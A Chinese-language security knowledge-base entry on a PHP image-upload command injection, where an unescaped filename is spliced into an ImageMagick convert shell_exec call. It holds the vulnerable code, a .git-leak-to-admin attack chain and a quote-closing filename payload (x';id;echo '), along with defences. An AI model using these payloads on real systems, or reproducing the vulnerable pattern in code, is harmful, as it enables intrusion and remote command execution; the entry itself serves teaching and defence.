---
id: web-generic-file-upload-filename-imagemagick-convert-shell-exec-cmdi
title: 图片上传 create() 用 shell_exec 拼 ImageMagick convert 命令：$_FILES 文件名追加 .png 后放在单引号内未转义，文件名带单引号/分号可闭合引号注入命令（.git 泄露 + psql dump 取后台口令后利用）
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-filename-imagemagick-convert-shell-exec-cmdi
tags:
- php
- file-upload
- command-injection
- imagemagick
- shell-exec
- filename-injection
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1437
  verified_at: '2026-12-20T19:32:24+08:00'
  notes: 已对照原文与截图核对：admin/new.php create() 把 $_FILES['image']['name'].'.png' 拼进单引号 convert 命令并 shell_exec、上传目录带引号文件名探测、.git 泄露 + psql dump 口令入口均与原文/截图一致；后台口令已打码；未实际复现
url: /docs/web/generic/file-upload/web-generic-file-upload-filename-imagemagick-convert-shell-exec-cmdi/
draft: false
kb_aliases:
- 上传文件名 ImageMagick 命令注入
- convert shell_exec 文件名注入
- _FILES name 拼进 shell_exec
- 缩略图命令注入
- 上传文件名引号闭合
---

## 一句话结论

后台图片上传的 `create()` 取 `$_FILES['image']['name']` 并追加 `.png` 作为文件名，`move_uploaded_file` 落盘后把完整路径拼进 `$command . " '" . $lrgImg . "' -resize '" . $size . "' '" . $smlImg . "'"` 交给 `shell_exec()` 调 ImageMagick convert 做缩略图。文件名被放进单引号内且未做任何转义：上传文件名含单引号（如 `3'.php` → 落盘 `3'.php.png`）即可闭合引号注入命令。原文经 `.git` 源码泄露（GitHack 拖源码）拿到后台口令进入该上传点，上传带引号文件名的文件后成功执行命令（拿到系统管理员全名）。

## 原理

- 源码（`admin/new.php` 的 `create()`）：
  ```php
  $command = '/usr/local/bin/convert';
  $size = 210;
  if(isset($_FILES['image']['tmp_name'])){
      $name = $_FILES['image']['name'].".png";
      ...
      $imageMagick = $command . " '" . $lrgImg . "' -resize '" . $size . "' '" . $smlImg . "'";
      shell_exec($imageMagick);
  }
  ```
- `$_FILES['image']['name']` 完全由客户端控制；路径两侧的单引号本意是让路径成为单个 shell 参数，但文件名自身含 `'` 时引号配对被打乱，闭合后可追加 `;cmd;`、`$(cmd)` 等注入任意命令。
- 服务端只追加 `.png`，没有 `basename`/`escapeshellarg` 等处理；含引号的文件名在 Linux 文件系统合法，`move_uploaded_file` 正常落盘，注入发生在同一请求的 `shell_exec`。
- 原文菜刀文件列表显示上传目录出现 `3".php.png`、`3'.php.png`、`3`.php.png`（反引号）、`3.php.png`、`shell.png` 等探测文件名，随后查到系统管理员用户全名 → 命令注入成功。
- 入口链：`.git` 泄露 → GitHack 拖下源码与 PostgreSQL 导出（`COPY users (id, login, password) FROM stdin; 1 admin <口令>`）→ 登录后台 → `admin/new.php` 上传。

## 触发条件

- 上传后处理把用户可控文件名（原始 `$_FILES['name']`）拼进 shell 命令（convert/identify/ffmpeg/rename 等），未用 `escapeshellarg`。
- PHP 有 `shell_exec`/`system` 等执行权限。
- 攻击者能到达该上传点并已拿到后台鉴权（`.git` 泄露、弱口令等）。
- 含引号/分号的文件名能通过上传表单传递并被 Linux 文件系统接受。

## 利用步骤

1. `.git` 目录泄露，用 GitHack 一类工具拖出源码与 SQL dump，拿到后台账号（示例 admin/<口令>）并登录。
2. 进入上传页面（`admin/new.php`），阅读 `create()` 源码确认文件名拼进 `shell_exec` 的 convert 命令。
3. 构造带引号的注入文件名（如 `x';id;echo '`），上传；`$name` 变成 `x';id;echo '.png`，拼进命令后闭合引号并执行 `id`。
4. 需要回显时让命令把输出写到可访问文件，或改用回连；原文通过命令注入读取系统信息（系统管理员全名）。
5. 继续按要求读 `/tmp/access.log` 等文件。

## PoC

```php
// admin/new.php create() 关键逻辑
$name = $_FILES['image']['name'].".png";
move_uploaded_file($_FILES['image']['tmp_name'], $mainDir.$name);
$lrgImg = $mainDir.$name;
$smlImg = $smalDir.$name;
$imageMagick = $command." '".$lrgImg."' -resize '".$size."' '".$smlImg."'";
shell_exec($imageMagick);
```

```text
拼出的命令（name=3'.php → 3'.php.png）：
/usr/local/bin/convert '/var/www/html/admin/uploads/3'.php.png' -resize '210' '/var/www/html/admin/uploads/small/3'.php.png'

注入形态（示意）：文件名 x';id;echo ' → 命令里出现 ';/.../uploads/x';id;echo '.png' → 执行 id
```

## 变体与关联

- 变体：反引号、`$()`、`|`、`&&` 等元字符；其他图像处理命令（ffmpeg、ImageMagick identify、GraphicsMagick）。
- 关联：[[upload-filename-param-rename-cmdi]]（独立 name 参数拼 rename/ping）、[[web-generic-file-upload-jquery-file-upload-uploadhandler-imagick-pingimage-rce]]（ImageMagick 解析链 RCE）。
- 边界：使用 escapeshellarg/escapeshellcmd、basename 随机重命名、文件名白名单时失效。

## 检测与防御

- 防御：文件名用 basename + 随机重命名，不用用户文件名做 shell 参数；外部命令用 escapeshellarg 或数组式 proc_open；上传目录禁止执行；及时清理 `.git`。
- 检测：上传文件名含引号/分号/`$()`/反引号；Web 进程派生 convert 且参数异常；uploads 目录出现带引号文件名的文件。
